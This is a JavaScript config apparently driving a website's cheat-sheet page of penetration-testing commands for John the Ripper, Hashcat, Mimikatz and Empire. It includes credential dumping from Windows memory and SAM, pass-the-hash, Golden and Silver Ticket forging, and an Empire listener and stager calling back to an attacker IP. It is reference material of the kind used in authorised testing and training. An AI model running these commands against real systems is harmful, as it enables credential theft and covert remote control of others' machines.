const toolsPostConfig = {
  "background": "../assets/images/atlantis.png",
  "tools":
  [
    {
      "id": "john",
      "name": "John the Ripper",
      "desc": "CPU-based password cracking",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Cracker simple] — john hash.txt",
        "[Wordlist] — john --wordlist=<wordlist> hash.txt",
        "[Incremental mode] — john --incremental hash.txt",
        "[Restore session] — john --restore",
        {
          "c": "---- Hash Types -----"
        },
        "[Auto-detect] — john hash.txt",
        "[MD5] — john --format=raw-md5 hash.txt",
        "[SHA1] — john --format=raw-sha1 hash.txt",
        "[NTLM] — john --format=NT hash.txt",
        "[bcrypt] — john --format=bcrypt hash.txt",
        {
          "c": "---- Password Lists -----"
        },
        "[Custom wordlist] — john --wordlist=custom.txt hash.txt",
        "[Wordlist + rules] — john --wordlist=rockyou.txt --rules hash.txt",
        {
          "c": "---- Rules -----"
        },
        "[Rules par défaut] — john --rules hash.txt",
        "[Rules single] — john --single hash.txt",
        "[Rules custom] — john --rules=KoreLogic hash.txt",
        {
          "c": "---- Output / Results -----"
        },
        "[Voir les mots trouvés] — john --show hash.txt",
        "[Voir les stats] — john --status",
        "[Output dans fichier] — john hash.txt --pot=cracked.pot",
        {
          "c": "---- Sessions -----"
        },
        "[Créer session] — john --session=mysession hash.txt",
        "[Restaurer session] — john --restore=mysession",
        {
          "c": "---- Performance -----"
        },
        "[Threads] — john --fork=4 hash.txt",
        "[Disable AVX] — john --disable-avx hash.txt",
        {
          "c": "---- Useful -----"
        },
        "[Convertir hash (unshadow)] — unshadow passwd shadow > hash.txt",
        "[Convertir hash (zip2john)] — zip2john file.zip > hash.txt",
        "[Convertir hash (rar2john)] — rar2john file.rar > hash.txt",
        "[Convertir hash (pdf2john)] — pdf2john.pl file.pdf > hash.txt",
        {
          "c": "---- Formats populaires -----"
        },
        "[ZIP] — john --format=zip hash.txt",
        "[RAR] — john --format=rar hash.txt",
        "[SSH private key] — john --format=ssh hash.txt",
        "[KeePass] — john --format=keepass hash.txt"
      ]
    },
    {
      "id": "hashcat",
      "name": "Hashcat",
      "desc": "GPU-accelerated password cracking",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Crack simple] — hashcat -m <mode> -a 0 hash.txt rockyou.txt",
        "[Auto wordlist] — hashcat -m <mode> hash.txt rockyou.txt",
        "[Show cracked] — hashcat -m <mode> hash.txt --show",
        {
          "c": "---- Attack Modes -----"
        },
        "[Dictionary] — hashcat -m <mode> -a 0 hash.txt wordlist.txt",
        "[Bruteforce] — hashcat -m <mode> -a 3 hash.txt '?a?a?a?a'",
        "[Hybrid dict + mask] — hashcat -m <mode> -a 6 hash.txt wordlist.txt '?d?d'",
        "[Hybrid mask + dict] — hashcat -m <mode> -a 7 hash.txt '?d?d' wordlist.txt",
        {
          "c": "---- Hash Modes -----"
        },
        "[MD5] — hashcat -m 0 hash.txt rockyou.txt",
        "[SHA1] — hashcat -m 100 hash.txt rockyou.txt",
        "[NTLM] — hashcat -m 1000 hash.txt rockyou.txt",
        "[bcrypt] — hashcat -m 3200 hash.txt rockyou.txt",
        "[Kerberos 5] — hashcat -m 13100 hash.txt rockyou.txt",
        "[Zip] — hashcat -m 13600 hash.txt rockyou.txt",
        "[RAR3] — hashcat -m 12500 hash.txt rockyou.txt",
        {
          "c": "---- Masks -----"
        },
        "[Lowercase 6 chars] — '?l?l?l?l?l?l'",
        "[Digits 4 chars] — '?d?d?d?d'",
        "[Mix 8 chars] — '?a?a?a?a?a?a?a?a'",
        {
          "c": "---- Rules -----"
        },
        "[Rules par défaut] — hashcat -m <mode> -a 0 hash.txt wordlist.txt -r rules/best64.rule",
        "[Rules combinées] — hashcat -m <mode> -a 0 hash.txt wordlist.txt -r rules/dive.rule",
        {
          "c": "---- Performance -----"
        },
        "[Optimisation] — hashcat -O -m <mode> hash.txt rockyou.txt",
        "[Limiter GPU] — hashcat --gpu-temp-abort=85 -m <mode> hash.txt rockyou.txt",
        "[Force] — hashcat --force -m <mode> hash.txt rockyou.txt",
        {
          "c": "---- Sessions -----"
        },
        "[Créer session] — hashcat -m <mode> -a 0 hash.txt rockyou.txt --session=myjob",
        "[Restaurer session] — hashcat --restore=myjob",
        {
          "c": "---- Output -----"
        },
        "[Potfile custom] — hashcat -m <mode> hash.txt rockyou.txt --potfile-path=my.pot",
        "[Disable potfile] — hashcat -m <mode> hash.txt rockyou.txt --potfile-disable",
        {
          "c": "---- Useful -----"
        },
        "[Benchmark] — hashcat -b",
        "[List hash modes] — hashcat --help | grep \"Hash modes\"",
        "[Convertir hash ZIP] — zip2john file.zip > hash.txt",
        "[Convertir hash RAR] — rar2john file.rar > hash.txt"
      ]
    },
    {
      "id": "mimikatz",
      "name": "Mimikatz",
      "desc": "Dump credentials and tickets from Windows",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Lancer mimikatz] — mimikatz.exe",
        "[Mode admin] — privilege::debug",
        "[Vérifier privilèges] — token::whoami",
        {
          "c": "---- Credentials -----"
        },
        "[Dump logon passwords] — sekurlsa::logonpasswords",
        "[Dump SAM] — lsadump::sam",
        "[Dump LSA secrets] — lsadump::secrets",
        "[Dump cached creds] — sekurlsa::cached",
        {
          "c": "---- NTLM / Hashes -----"
        },
        "[Dump NTLM hash] — sekurlsa::msv",
        "[Dump Kerberos tickets] — sekurlsa::kerberos",
        "[Dump all creds] — sekurlsa::credman",
        {
          "c": "---- Pass-The-Hash -----"
        },
        "[PTH (NTLM)] — sekurlsa::pth /user:<USER> /domain:<DOMAIN> /ntlm:<HASH> /run:cmd.exe",
        {
          "c": "---- Pass-The-Ticket -----"
        },
        "[Lister tickets] — kerberos::list",
        "[Exporter ticket] — kerberos::list /export",
        "[Injecter ticket] — kerberos::ptt <ticket.kirbi>",
        {
          "c": "---- Golden Ticket -----"
        },
        "[Créer Golden Ticket] — kerberos::golden /user:<USER> /domain:<DOMAIN> /sid:<SID> /krbtgt:<HASH> /id:500",
        "[Injecter Golden Ticket] — kerberos::ptt <ticket.kirbi>",
        {
          "c": "---- Silver Ticket -----"
        },
        "[Créer Silver Ticket] — kerberos::silver /domain:<DOMAIN> /sid:<SID> /target:<SPN> /rc4:<HASH>",
        {
          "c": "---- LSA / Security -----"
        },
        "[Activer WDigest] — misc::wdigest /enable",
        "[Désactiver WDigest] — misc::wdigest /disable",
        "[Dump DPAPI master keys] — dpapi::masterkey /system",
        {
          "c": "---- Tokens -----"
        },
        "[Lister tokens] — token::list",
        "[Voler token] — token::elevate",
        {
          "c": "---- Debug / Dev -----"
        },
        "[Modules chargés] — !process",
        "[Infos système] — version",
        {
          "c": "---- Remote / DCOM -----"
        },
        "[Dump via remote] — sekurlsa::logonpasswords /remote:<IP>",
        {
          "c": "---- Useful -----"
        },
        "[Clear screen] — cls",
        "[Quitter] — exit"
      ]
    },
    {
      "id": "empire",
      "name": "Empire",
      "desc": "Post-exploitation and PowerShell agents",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Démarrer le serveur] — powershell-empire server",
        "[Démarrer le client] — powershell-empire client",
        {
          "c": "---- Listeners & Stagers -----"
        },
        "[Créer un listener] — uselistener http; set Host http://<IP>:8080; execute",
        "[Générer un stager] — usestager multi/launcher; set Listener http; generate",
        {
          "c": "---- Agents -----"
        },
        "[Lister les agents] — agents",
        "[Interagir] — interact <AGENT_NAME>",
        "[Exécuter une commande] — shell whoami"
      ]
    }
  ]
};
